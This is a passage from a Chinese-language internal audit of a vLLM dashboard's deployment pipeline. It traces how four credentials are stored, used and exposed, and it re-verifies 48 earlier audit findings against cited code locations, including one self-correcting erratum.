- 使用：`_load_config` 解密进内存（remote_client.py:126-129）→ ssh.py 连接池（strict known_hosts TOFU，data/ssh_known_hosts 0600，当前 0 字节=待首连）→ 全部远端操作（GPU 监控/模型启停/部署管线）；sudo 密码经 SSH channel stdin 落 .7 的 /tmp/.vdb_pw_*（0600，终态分支清理，deployment_task_ctx.py:167-213）
- 暴露面：API 响应恒掩码（CREDENTIAL_MASK ***）；请求日志对 /api/v1/config/server 跳过 body 捕获（middleware.py:134、:177）；日志全局 _RedactApiKeyFilter。**残留**：解密失败清空路径（F-OPS-13）；.7 上 /tmp/.vdb_pw_* 被 SIGKILL 时残留（job_files 覆盖 reattach 清理，kill -9 场景无覆盖——10-16 advisory 既有项）。

**链 B：Dashboard API key（面板访问门禁）**
- 来源：操作者在 .env 设 `VLLM_DASHBOARD_API_KEY`（可选，留空=开放，.env.example:13-15 明示）；部署侧同源 `DEPLOY_API_KEY`
- 存储：本地 .env（gitignore:11，git 历史实测从未入库；docker 构建上下文经 .dockerignore:12-16 排除全 env 变体）；容器侧经 0600 --env-file（server_deploy.py:28、:41-54、:349）注入 VLLM_DASHBOARD_API_KEY env
- 使用：backend 鉴权中间件（hmac.compare_digest，middleware.py:210-213）；前端首访弹窗索取并存 localStorage（10-23 C-7 已知：明文过 LAN HTTP，低现实性）
- 暴露面：容器 Config.Env（.9 本机 docker inspect 可读）；KEY_FILE 遗留 .9（F-OPS-11）；健康探测经 sed 运行时解析、不进命令行（C-2 修复在位，server_deploy.py:31-39）；无 key 时 /health 探测不带 header（Dockerfile:63 与 deploy 探测一致语义）。

**链 C：SERVER_PASS（部署工具 → 10.131.1.9）**
- 来源：操作者环境变量（README.md:53-62 文档化 `export` 模式）
- 存储：仅进程 env（os.environ.get，server_deploy.py:498-501）；不写文件、不进日志、异常栈不含值（connect() 的 paramiko 异常不回显密码）
- 使用：paramiko 密码认证连 .9（:114，仅密码、无 key 支持）
- 暴露面：`set X=p&python` 模式下 cmd.exe 命令行窗口期含明文（WMI 本机可见）；export 入 shell history；/proc environ 同用户可读（F-OPS-11）。**不用于** .7（.7 凭据走链 A）。

**链 D：vLLM 模型 API key（model_launch_configs）**
- 来源：用户启动配置 start_command（可含 `--api-key`）/ env_vars
- 存储：data/model_launch_configs/*.json 明文 start_command 串（3 个现存文件实测**均不含** --api-key，当前无实际 key 落盘），目录 700 + 文件 600（model_launch_config.py:201、:244，C-4 修复在位）
- 使用：经 console PTY 下发 .7 启动 vLLM；后端可提取 api_key 供 runtime-status 有意回显（middleware.py:132 注释）
- 暴露面：目录 700 限服务用户；请求日志对 launch-config body 排除（middleware.py:134 含该路径，SEC-2 修复在位）；runtime-status 回显为既有设计（C-4 已知残余）。

---

## 旧审计声称复核（部署相关项，逐项对码验证）

判定：已修复 = 声称的修复实测在位；未修复 = 声称修复但现状不符；部分修复 = 核心在位、残余面另列（对应本文件 F-OPS 编号）。

| 旧审计项（来源） | 原声称/期望 | 现状（file:line） | 判定 |
|---|---|---|---|
| 10-16 B1（0.0.0.0+空 key+docs） | docs/openapi 纳入门禁或生产禁用；敏感产品默认拒绝开放 | docs 部分：main.py:80 `docs_url=None, redoc_url=None, openapi_url=None`；开放访问部分：settings.py:6-12 保持 0.0.0.0+空 key（2026-10-16 用户裁决威胁模型，10-22 已知项-1，xfail 测试锁定） | 部分修复（docs 已修；开放访问按裁决保留，见 F-OPS-07） |
| 10-16 B2（WS URL 明文带 key） | 改一次性 ticket | ws 走一次性 ticket（secrets.token_urlsafe、单次消费、60s TTL——10-23 §六"已核实无问题"复核在位；本审计未重查前端调用链，采信 10-23 对码结论） | 已修复 |
| 10-16 B3（install-status 任意文件读） | log_file 白名单 | 10-17 §四回归抽查"install-status 白名单（B3）…全部未被后续提交改动"+10-23 §六"所有用户可控参数 shlex.quote 或字符集白名单（…log_file…）" | 已修复 |
| 10-15 P2-1（key 缺失保存时凭据永久清空） | 解密失败保留密文并拒绝覆盖 | credentials.py:27-45 仍返回 ""（仅 warning）；保存路径无拒绝逻辑 | 未修复（残余，见 F-OPS-13） |
| 10-20 P1-5（CI 缺 pytest） | CI 改跑 pytest | ci.yml:27 `pip install … pytest` + :87 `python -m pytest tests -q` | 已修复 |
| 10-20 P1-6（ps1 缺前端构建步骤） | ps1 补齐 [5/5] | install.ps1:111-133、native_install.ps1:65-87 均有 npm ci+build+降级警告 | 已修复 |
| 10-20 P2-18（unhealthy 无动作） | 外部 cron 重启或文档明示 | tools/health_watch.sh 在库（1-17），注释声明已装 .9 crontab（手工安装，见 F-OPS-16） | 已修复（脚本在位；运维管理缺口另列 F-OPS-16） |
| 10-20 P2-19（.env.example 缺 11 变量） | 补全 | .env.example:19-50 全部 11 项在位（SSH_STRICT_HOST_KEY/VLLM_PYTHON_PATH/API_TIMEOUT/BENCHMARK_TIMEOUT/CHAT_TIMEOUT/STATUS_SYNC_TIMEOUT/SSH_CMD_TIMEOUT/HARDWARE_PROBE_TIMEOUT/CORS_ALL/STATIC_DIR/LOG_LEVEL） | 已修复 |
| 10-20 P3-10（默认 REPO=GitHub） | 改默认 Gitea | install.sh:13、install.ps1:15 默认 10.131.1.14 Gitea | 已修复（新面见 F-OPS-01） |
| 10-20 P3-13（start.sh/ps1 进程匹配漂移） | ps1 补第三模式 | start.ps1:32 三模式与 start.sh:27-36 对齐 | 已修复 |
| 10-20 P3-16（sudo 密码换行截断） | 拒绝含换行密码 | deployment_task_ctx.py:156-163 `DeploymentError` 显式拒绝 | 已修复 |
| 10-22 INF-1（管线不注入 API key） | docker run 透传 key + 无 key 警告 | server_deploy.py:347-351 `--env-file` + `WARNING: … auth open` | 已修复 |
| 10-22 INF-2（部署失败无回滚） | 记录旧镜像 + 失败回滚 | :337-340 `docker inspect` 记录 old_image；:269-289 `_roll_back`（同参数 rerun + health gate 复验）；:362-369/:387-390 双路径触发 | 已修复 |
| 10-22 INF-3（/health 纯存活） | 加 static+data 可写探针 | main.py:135-155：static index.html 存在性 + `os.access(DATA_DIR, W_OK)`，失败 503 degraded | 已修复 |
| 10-22 INF-4（双 deploy 语义混淆） | 改名/文档区分 | native_install.*（原 deploy.*）+ README.md:64 明示生产走 server_deploy.py | 已修复 |
| 10-22 INF-5（构建阶段无镜像） | ARG 传 registry | Dockerfile:6 `ARG NPM_REGISTRY` + :20 `ARG PIP_INDEX_URL`（opt-in） | 已修复 |
| 10-22 INF-6（tar 打整个工作区） | git archive/文件级排除 | server_deploy.py:128-201 `git ls-files` 仅 SHIP_FILES+SHIP_DIRS（data/、.env、untracked 永不入包；:177-182 未跟踪警告） | 已修复 |
| 10-22 INF-7（push 硬编码 origin） | 改推 gitea | :479-480 `git push gitea master` | 已修复 |
| 10-22 INF-8（基础镜像浮动 tag） | pin digest | Dockerfile:1/:16 仍为 node:22-slim/python:3.12-slim（10-23 E-6 再次确认，内网低风险接受） | 未修复（已知接受，见 F-OPS-09） |
| 10-22 INF-9（ipmitool 进镜像） | （有意功能，风险注记） | Dockerfile:25 仍在（有意保留，B1 模型下注记） | 维持现状（裁决接受） |
| 10-22 INF-10（失败路径不清理部署产物） | try/finally 全路径清理 | :291-310 `deploy()` finally 全终态清本地 tar + 远端 tar/BUILD_DIR（镜像保留供取证） | 已修复 |
| 10-22 INF-11（健康门固定窗口 + rm 吞错） | 窗口可配 + rm 后校验 | :235-236 DEPLOY_HEALTH_ATTEMPTS/INTERVAL；:252-267 `_stop_and_remove` 删净校验（残留即 RuntimeError 中止） | 已修复 |
| 10-22 INF-12（.dockerignore 缺 .env.*） | 加 .env.* | .dockerignore:16 `.env.*`（注释引 INF-12） | 已修复 |
| 10-22 INF-13（CI 只 build 不 run） | 加 smoke | ci.yml:130-147 `docker run` + 12 次 /health 轮询 + 失败打日志 | 已修复 |
| 10-22 INF-14（一行安装不升级） | 显式提示 | install.sh:24-30 / install.ps1:26-32 "本脚本不会升级已有安装"+ 升级指引 | 已修复（按裁决以提示实现） |
| 10-22 INF-15（static/ 未入 gitignore） | 补 .gitignore | .gitignore:53-54 `static/` + `static.bak.*`（注释引 INF-15） | 已修复 |
| 10-23 E-1（run 失败/SSH 断无回滚） | 双容器或自动回滚 | :353-361 `RUN INTERRUPTED` → rc=1 → :364-366 `_roll_back`；:372-378 health gate SSH 断 → healthy=False → 回滚 | 已修复 |
| 10-23 E-2（未跟踪新文件静默漏包） | 醒目 WARNING | :150-182 `_untracked_ship_files` + 逐文件 WARNING + 汇总提示 | 已修复 |
| 10-23 E-3（CI lock 检查正则必失败） | rstrip 续行符 | ci.yml:53 `line.rstrip("\\").strip()`（注释引 E-3） | 已修复 |
| 10-23 E-4（容器日志无界） | --log-opt 封顶 | :224-225 `--log-opt max-size=50m --log-opt max-file=5`（回滚路径复用同函数） | 已修复 |
| 10-23 E-5（pip 无 --require-hashes） | 加 flag | Dockerfile:38-40 + ci.yml:26 `--require-hashes -r requirements-lock.txt` | 已修复 |
| 10-23 E-6（基础镜像浮动 tag） | pin | 同 INF-8，未变 | 未修复（已知接受） |
| 10-23 E-7（verify 5/6 项不带 key） | 复用 header 逻辑 | :62-67 `_api_get_cmd` 含 `_key_header_arg()`；:457-463 [5/7][6/7] 走该函数 | 已修复 |
| 10-23 E-8（并发部署无互斥） | 锁文件 | :75-93 `.deploy.lock` flock/msvcrt 进程级锁（仅单部署机内有效，跨机并发仍无防护——低现实性，不单列） | 已修复 |
| 10-23 E-9（start.ps1/native_install.ps1 缺 BOM） | 两文件补 BOM | 字节实测：start.ps1 无 BOM（`5b 43 6f`）、native_install.ps1 无 BOM（`0d 0a 23`）；install.ps1 有（`ef bb bf`） | 未修复（见 F-OPS-10） |
| 10-23 E-11（后端死亡仍打 Started） | 显著提示/退出 | start.sh:92-100 `backend_dead` → 错误横幅 + "The frontend is NOT started." + exit 1 | 已修复 |
| 10-23 C-2（key 暴露于进程表/容器 env） | 0600 --env-file + 探测本地读 key | :31-54（key 文件 0600 SFTP 落地 + sed 解析）+ :349 `--env-file`；命令行/容器 -e 均无 key | 已修复（残留面见 F-OPS-11） |
| 10-23 C-3（HF token 进远端 cmdline） | stdin + 0600 文件 | model_ops.py:99-137（`read -r VDB_TOK` → 0600 文件 → `rm -f`；长驻进程 env 残留为文档化接受残余） | 已修复 |
| 10-23 C-4（launch-config 明文落盘） | 加密或目录 700 | model_launch_config.py:201（base_dir 700，每次初始化）+ :244（每文件 600，每次保存） | 已修复 |
| 10-23 SEC-3（docs 匿名可见） | docs_url 等置 None | main.py:80 三项 None | 已修复 |
| 10-23 C-1 / 10-22 SEC-1（body 无界读入） | Content-Length 门 | main.py:88-89 `body_size_gate_middleware` 最外层 + middleware.py:140/:177-185 256KB 预览门 | 已修复 |
| 10-23 SEC-2（launch-config body 进请求日志） | 排除表加路径 | middleware.py:134 `_CREDENTIAL_BODY_PATHS` 含 `/api/v1/models/launch-config` | 已修复 |
| 10-22 REM-1（strict host-key 首连死锁） | 握手移出锁外 | ssh.py:82-103（锁只包 load_host_keys 文件 I/O，10-23 §7.1 复核在位） | 已修复（部署工具侧遗漏另列 F-OPS-04） |
| 10-23 B-1（部署停 vLLM 无停止窗口） | begin/end_stop_window | model_lifecycle.py:44-73 + deployment_task_manager.py:160/:187 包全程 | 已修复 |
| 10-23 B-2（vllm×rollback 无互斥） | 并入同一域 | deployment_common.py:90-91 `("vllm","rollback_vllm")` 双向 | 已修复 |
| 10-23 B-4（部署日志无修剪） | 启动修剪 | deployment_task_manager.py:38-74 `_prune_old_logs`（每次启动保留 N 新） | 已修复 |
| 10-23 B-5（reboot 无跨域互斥） | 加入互斥域 | deployment_common.py:92-95 `reboot: (driver,cuda,vllm,rollback_vllm)` 单向 | 已修复 |
| 10-23 B-6（驱动 purge 无自愈） | 失败自动重装/打印命令 | deployment_pipelines_env.py 仍为先 purge 后装、失败仅 failed（且 11-04 01db8d9 删除 UI 回滚入口，后端端点保留） | 未修复（恶化，见 F-OPS-14）【勘误 2026-11-04 门禁复验：本行"未修复"判定有误。B-6 自愈修复（step 2 失败自动重装 previous_pkg + 失败打印可复制手工命令，deployment_pipelines_env.py:65-94，代码注释自认 "Audit 2026-10-23 B-6"）由 commit b29f469（2026-10-23 审核批 3）引入，`git merge-base --is-ancestor b29f469 fff7c4c` 证实审计基线已含，tests/test_audit_2026_10_23_batch3.py 4 用例锁定。本行沿用了 10-23 旧判定未对当前代码反向取证。"UI 回滚入口删除收窄恢复路径"部分仍成立，见 F-OPS-14】 |

**复核统计**：48 项部署相关声称中，41 项已修复（逐条对码在位）、1 项部分修复（10-16 B1：docs 已修、开放访问按裁决保留）、4 项未修复（10-15 P2-1 / 10-22 INF-8 / 10-23 E-6 / 10-23 E-9，其中 E-6 与 INF-8 为同一问题的两次报出）、1 项恶化未修复（10-23 B-6：11-04 删除 UI 回滚入口使恢复路径收窄）、1 项裁决接受维持现状（10-22 INF-9 ipmitool 有意保留）。未发现"声称已修复但实际回归丢失"的项（E-9 判定为从未落实而非回归——start.ps1 mtime 晚于 10-23 报告且仍无 BOM，无 BOM 被后续编辑剥离的证据）。

---

## 附：审核边界与未覆盖项声明

- 本文件仅覆盖部署与运维链（任务 #5 范围）。后端执行器内部（remote_executor/deployment_service/watchdog）、前端契约、测试套件由并行任务覆盖；本文件对 backend 的引用仅为验证部署链声称（/health 探针、Fernet 路径、互斥域）所需的最小读码。
- .9 的 crontab（health_watch 安装态）、.7 的 /tmp 残留实况、镜像层实测（docker inspect）需真实主机访问，本审计按纯静态约束未执行，相关结论均标注为"注释声明"或"代码推断"。
- 所有凭据值仅以结构（长度/前缀/类型）记录，无任何真实值出现在本文件。
